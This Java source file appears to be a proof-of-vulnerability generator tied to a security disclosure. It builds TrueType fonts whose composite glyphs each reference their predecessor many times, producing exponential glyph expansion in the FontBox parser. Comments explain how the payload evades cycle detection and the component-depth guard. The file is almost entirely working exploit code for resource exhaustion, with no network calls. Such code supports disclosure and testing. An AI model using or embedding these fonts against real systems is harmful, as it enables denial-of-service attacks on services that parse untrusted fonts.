package io.github.ssc_fort.pov.fontbox;

import java.util.Map;
import java.util.TreeMap;

/**
 * Builds the composite-glyph DAG payload in process, so {@code generate(depth)} mints a font at each
 * level rather than reading pre-built files from disk. A Java port of {@code go-ttt/ttfgen/ttfgen.go},
 * which is itself a port of {@code disclosures/fontbox/01-composite-glyph-dag/make_dag_ttf.py} —
 * that one needs Python and fontTools; nothing here needs anything outside the JDK.
 *
 * <p>The payload: glyph 0 is {@code .notdef}, glyph 1 is a leaf of {@code squares} disjoint squares,
 * and glyphs 2..levels+1 are composite glyphs, each naming its predecessor {@code fanout} times.
 * Naming the same child more than once is valid OpenType — it is how stacked diacritics are built —
 * so no cycle exists and cycle detection never fires. A consumer that expands the chain does
 * {@code fanout^levels} leaf resolutions from a file that grows by about 8 bytes per component.
 *
 * <p>The top composite glyph is mapped to 'A' and the leaf to 'B', so a consumer reaches the whole
 * chain through one {@code getPath("uni0041")}.
 */
final class TtfGen {

    private TtfGen() {}

    // composite glyph component flags
    private static final int ARGS_ARE_WORDS   = 0x0001;
    private static final int ARGS_ARE_XY      = 0x0002;
    private static final int MORE_COMPONENTS  = 0x0020;

    private static final int ON_CURVE_POINT   = 0x01;
    private static final int SQUARE_SIDE      = 8;
    private static final int SQUARE_PITCH     = 12;
    private static final int SQUARES_PER_ROW  = 64;
    private static final int COMPONENT_STRIDE = 10;  // x offset between a composite's components

    /** Number of times the leaf is resolved: fanout^levels. Saturates rather than overflowing. */
    static long expansions(int fanout, int levels) {
        long n = 1;
        for (int i = 0; i < levels; i++) {
            if (n > Long.MAX_VALUE / Math.max(1, fanout)) return Long.MAX_VALUE;
            n *= fanout;
        }
        return n;
    }

    /** Builds the font. numGlyphs = levels + 2 (.notdef, leaf, level1..levelL); top glyph = levels+1. */
    static byte[] dag(int fanout, int levels, int squares) {
        if (fanout < 1) fanout = 1;
        if (levels < 1) levels = 1;
        if (squares < 1) squares = 1;

        int numGlyphs = levels + 2;
        int top = levels + 1;

        Buf glyf = new Buf();
        Buf loca = new Buf();
        buildGlyf(fanout, levels, squares, glyf, loca);

        Map<String, byte[]> tables = new TreeMap<>();   // the directory must be sorted by tag
        tables.put("head", buildHead(fanout));
        tables.put("hhea", buildHhea(numGlyphs));
        tables.put("maxp", buildMaxp(fanout, levels, squares, numGlyphs));
        tables.put("hmtx", buildHmtx(numGlyphs));
        tables.put("cmap", buildCmap(top, 1));
        tables.put("loca", loca.toByteArray());
        tables.put("glyf", glyf.toByteArray());
        tables.put("name", new byte[] { 0, 0, 0, 0, 0, 6 });   // format 0, zero records, strings at 6
        tables.put("post", buildPost());
        tables.put("OS/2", buildOS2());
        return assemble(tables);
    }

    // ------------------------------------------------------------------------------------ glyf

    /** Lays out every glyph and the long-format loca index over them, each entry padded to four bytes. */
    private static void buildGlyf(int fanout, int levels, int squares, Buf glyf, Buf loca) {
        byte[][] entries = new byte[levels + 2][];
        entries[0] = new byte[0];              // .notdef: no contours, so a zero-length entry
        entries[1] = leaf(squares);
        for (int lvl = 1; lvl <= levels; lvl++) {
            int child = (lvl == 1) ? 1 : lvl;  // level 1 names the leaf; level n names level n-1
            entries[lvl + 1] = composite(fanout, child);
        }

        int off = 0;
        for (byte[] e : entries) {
            loca.be32(off);
            glyf.raw(e);
            while (glyf.size() % 4 != 0) glyf.u8(0);
            off = glyf.size();
        }
        loca.be32(off);                        // loca holds numGlyphs+1 offsets
    }

    /**
     * A simple glyph of {@code squares} disjoint 8x8 squares laid out in rows. Every point is
     * on-curve and every coordinate is a 16-bit delta — larger than the shortest possible encoding,
     * and far simpler to be sure of.
     */
    private static byte[] leaf(int n) {
        int[][] pts = new int[4 * n][2];
        int xMax = 0, yMax = 0;
        for (int i = 0; i < n; i++) {
            int x = (i % SQUARES_PER_ROW) * SQUARE_PITCH;
            int y = (i / SQUARES_PER_ROW) * SQUARE_PITCH;
            pts[4 * i]     = new int[] { x,               y };
            pts[4 * i + 1] = new int[] { x + SQUARE_SIDE, y };
            pts[4 * i + 2] = new int[] { x + SQUARE_SIDE, y + SQUARE_SIDE };
            pts[4 * i + 3] = new int[] { x,               y + SQUARE_SIDE };
            xMax = Math.max(xMax, x + SQUARE_SIDE);
            yMax = Math.max(yMax, y + SQUARE_SIDE);
        }

        Buf b = new Buf();
        b.be16(n);          // numberOfContours
        b.be16(0);          // xMin
        b.be16(0);          // yMin
        b.be16(xMax);
        b.be16(yMax);
        for (int i = 1; i <= n; i++) b.be16(4 * i - 1);   // endPtsOfContours
        b.be16(0);          // instructionLength
        for (int i = 0; i < pts.length; i++) b.u8(ON_CURVE_POINT);
        int prev = 0;
        for (int[] p : pts) { b.be16(p[0] - prev); prev = p[0]; }
        prev = 0;
        for (int[] p : pts) { b.be16(p[1] - prev); prev = p[1]; }
        return b.toByteArray();
    }

    /** Names {@code child} fanout times, offset along x so the components do not sit exactly on top of one another. */
    private static byte[] composite(int fanout, int child) {
        Buf b = new Buf();
        b.be16(-1);         // numberOfContours < 0 marks a composite glyph
        b.be16(0);          // xMin
        b.be16(0);          // yMin
        b.be16(SQUARE_SIDE + (fanout - 1) * COMPONENT_STRIDE);
        b.be16(SQUARE_SIDE);
        for (int i = 0; i < fanout; i++) {
            int flags = ARGS_ARE_WORDS | ARGS_ARE_XY;
            if (i < fanout - 1) flags |= MORE_COMPONENTS;
            b.be16(flags);
            b.be16(child);
            b.be16(i * COMPONENT_STRIDE);   // x offset
            b.be16(0);                      // y offset
        }
        return b.toByteArray();
    }

    // --------------------------------------------------------------------------- other tables

    private static byte[] buildHead(int fanout) {
        Buf b = new Buf();
        b.be32(0x00010000); // version
        b.be32(0x00010000); // fontRevision
        b.be32(0);          // checkSumAdjustment, patched in assemble
        b.be32(0x5F0F3CF5); // magicNumber
        b.be16(0x0003);     // flags
        b.be16(1000);       // unitsPerEm
        b.be32(0); b.be32(0);   // created  (LONGDATETIME, epoch 1904)
        b.be32(0); b.be32(0);   // modified
        b.be16(0);          // xMin
        b.be16(0);          // yMin
        b.be16(SQUARE_SIDE + (fanout - 1) * COMPONENT_STRIDE);
        b.be16(SQUARE_SIDE);
        b.be16(0);          // macStyle
        b.be16(3);          // lowestRecPPEM
        b.be16(2);          // fontDirectionHint
        b.be16(1);          // indexToLocFormat: long, so loca is uint32
        b.be16(0);          // glyphDataFormat
        return b.toByteArray();
    }

    private static byte[] buildHhea(int numGlyphs) {
        Buf b = new Buf();
        b.be32(0x00010000);
        b.be16(800);        // ascender
        b.be16(-200);       // descender
        b.be16(0);          // lineGap
        b.be16(1000);       // advanceWidthMax
        b.be16(0);          // minLeftSideBearing
        b.be16(0);          // minRightSideBearing
        b.be16(1000);       // xMaxExtent
        b.be16(1);          // caretSlopeRise
        b.be16(0);          // caretSlopeRun
        b.be16(0);          // caretOffset
        b.be16(0); b.be16(0); b.be16(0); b.be16(0);   // reserved x4
        b.be16(0);          // metricDataFormat
        b.be16(numGlyphs);  // numberOfHMetrics
        return b.toByteArray();
    }

    private static byte[] buildMaxp(int fanout, int levels, int squares, int numGlyphs) {
        // maxCompositePoints and maxCompositeContours are the true expanded counts, which overflow
        // uint16 for anything interesting. fontTools clamps them and so do we: the field is advisory,
        // and no consumer here allocates from it.
        //
        // maxComponentDepth is NOT advisory for fontbox — GlyphTable.getGlyphData throws once
        // level > maxp.getMaxComponentDepth(). We declare the payload's true depth, so the guard is
        // never approached; that is the point the disclosure rests on (the cap is attacker-declared
        // up to uint16, and it bounds depth, not breadth).
        Buf b = new Buf();
        b.be32(0x00010000);
        b.be16(numGlyphs);
        b.be16(clamp(4 * squares));   // maxPoints
        b.be16(clamp(squares));       // maxContours
        b.be16(0xFFFF);               // maxCompositePoints (clamped)
        b.be16(0xFFFF);               // maxCompositeContours (clamped)
        b.be16(2);                    // maxZones
        b.be16(0);                    // maxTwilightPoints
        b.be16(0);                    // maxStorage
        b.be16(0);                    // maxFunctionDefs
        b.be16(0);                    // maxInstructionDefs
        b.be16(0);                    // maxStackElements
        b.be16(0);                    // maxSizeOfInstructions
        b.be16(clamp(fanout));        // maxComponentElements
        b.be16(clamp(levels));        // maxComponentDepth
        return b.toByteArray();
    }

    private static byte[] buildHmtx(int numGlyphs) {
        Buf b = new Buf();
        for (int i = 0; i < numGlyphs; i++) {
            b.be16(1000);   // advanceWidth
            b.be16(0);      // leftSideBearing
        }
        return b.toByteArray();
    }

    /** Maps 'A' to the top composite glyph and 'B' to the leaf, in a two-segment format 4 subtable
     *  under a (3,1) encoding record. */
    private static byte[] buildCmap(int top, int leafGlyph) {
        Buf sub = new Buf();
        sub.be16(4);        // format
        sub.be16(0);        // length, patched below
        sub.be16(0);        // language
        sub.be16(4);        // segCountX2 (2 segments)
        sub.be16(4);        // searchRange
        sub.be16(1);        // entrySelector
        sub.be16(0);        // rangeShift
        sub.be16('B');
        sub.be16(0xFFFF);   // endCode
        sub.be16(0);        // reservedPad
        sub.be16('A');
        sub.be16(0xFFFF);   // startCode
        sub.be16(0);
        sub.be16(1);        // idDelta
        // idRangeOffset[0] counts bytes from its own address to glyphIdArray[0]: the two-entry
        // idRangeOffset array is 4 bytes wide.
        sub.be16(4);
        sub.be16(0);
        sub.be16(top);       // glyphIdArray: 'A'
        sub.be16(leafGlyph); // glyphIdArray: 'B'
        byte[] s = sub.toByteArray();
        s[2] = (byte) (s.length >>> 8);
        s[3] = (byte) s.length;

        Buf b = new Buf();
        b.be16(0);          // version
        b.be16(1);          // numTables
        b.be16(3);          // platformID: Windows
        b.be16(1);          // encodingID: Unicode BMP
        b.be32(12);
        b.raw(s);
        return b.toByteArray();
    }

    private static byte[] buildPost() {
        Buf b = new Buf();
        b.be32(0x00030000); // version 3.0: no glyph names
        b.be32(0);          // italicAngle
        b.be16(-100);       // underlinePosition
        b.be16(50);         // underlineThickness
        for (int i = 0; i < 5; i++) b.be32(0);
        return b.toByteArray();
    }

    private static byte[] buildOS2() {
        byte[] b = new byte[96];    // version 4, all-zero apart from the fields below
        putBe16(b, 0, 4);           // version
        putBe16(b, 4, 400);         // usWeightClass
        putBe16(b, 6, 5);           // usWidthClass
        byte[] vend = { 'N', 'O', 'N', 'E' };
        System.arraycopy(vend, 0, b, 58, 4);   // achVendID
        putBe16(b, 64, 0x40);       // fsSelection: REGULAR
        putBe16(b, 66, 'A');        // usFirstCharIndex
        putBe16(b, 68, 'B');        // usLastCharIndex
        putBe16(b, 70, 800);        // sTypoAscender
        putBe16(b, 72, -200);       // sTypoDescender
        putBe16(b, 76, 800);        // usWinAscent
        putBe16(b, 78, 200);        // usWinDescent
        return b;
    }

    // ----------------------------------------------------------------------------- container

    /** Writes the table directory and the tables, four-byte aligned, then patches
     *  head.checkSumAdjustment with the whole-file checksum. */
    private static byte[] assemble(Map<String, byte[]> tables) {
        int n = tables.size();
        int entrySelector = 0;
        while (1 << (entrySelector + 1) <= n) entrySelector++;
        int searchRange = 16 * (1 << entrySelector);

        Buf out = new Buf();
        out.be32(0x00010000);   // sfntVersion: TrueType outlines
        out.be16(n);
        out.be16(searchRange);
        out.be16(entrySelector);
        out.be16(16 * n - searchRange);

        int offset = 12 + 16 * n;
        for (Map.Entry<String, byte[]> e : tables.entrySet()) {
            for (char c : e.getKey().toCharArray()) out.u8(c);
            out.be32(checksum(e.getValue()));
            out.be32(offset);
            out.be32(e.getValue().length);
            offset += align4(e.getValue().length);
        }
        int headAt = 0;
        for (Map.Entry<String, byte[]> e : tables.entrySet()) {
            if (e.getKey().equals("head")) headAt = out.size();
            out.raw(e.getValue());
            while (out.size() % 4 != 0) out.u8(0);
        }

        byte[] bytes = out.toByteArray();
        putBe32(bytes, headAt + 8, 0xB1B0AFBA - checksum(bytes));
        return bytes;
    }

    /** Big-endian uint32 sum with wraparound; the tail is padded with zeros. */
    private static int checksum(byte[] b) {
        int sum = 0;
        int i = 0;
        for (; i + 3 < b.length; i += 4) sum += be32At(b, i);
        int rem = b.length - i;
        if (rem > 0) {
            int last = 0;
            for (int k = 0; k < 4; k++) last = (last << 8) | (k < rem ? (b[i + k] & 0xFF) : 0);
            sum += last;
        }
        return sum;
    }

    private static int be32At(byte[] b, int i) {
        return ((b[i] & 0xFF) << 24) | ((b[i + 1] & 0xFF) << 16) | ((b[i + 2] & 0xFF) << 8) | (b[i + 3] & 0xFF);
    }

    private static void putBe16(byte[] b, int i, int v) {
        b[i] = (byte) (v >>> 8); b[i + 1] = (byte) v;
    }

    private static void putBe32(byte[] b, int i, int v) {
        b[i] = (byte) (v >>> 24); b[i + 1] = (byte) (v >>> 16); b[i + 2] = (byte) (v >>> 8); b[i + 3] = (byte) v;
    }

    private static int align4(int n) { return (n + 3) & ~3; }

    private static int clamp(int n) { return (n > 0xFFFF || n < 0) ? 0xFFFF : n; }

    /** A growable big-endian byte sink. */
    private static final class Buf {
        private byte[] a = new byte[256];
        private int len;

        void u8(int v) {
            if (len == a.length) a = java.util.Arrays.copyOf(a, a.length * 2);
            a[len++] = (byte) v;
        }
        void be16(int v) { u8(v >>> 8); u8(v); }
        void be32(int v) { u8(v >>> 24); u8(v >>> 16); u8(v >>> 8); u8(v); }
        void raw(byte[] b) { for (byte x : b) u8(x); }
        int size() { return len; }
        byte[] toByteArray() { return java.util.Arrays.copyOf(a, len); }
    }
}
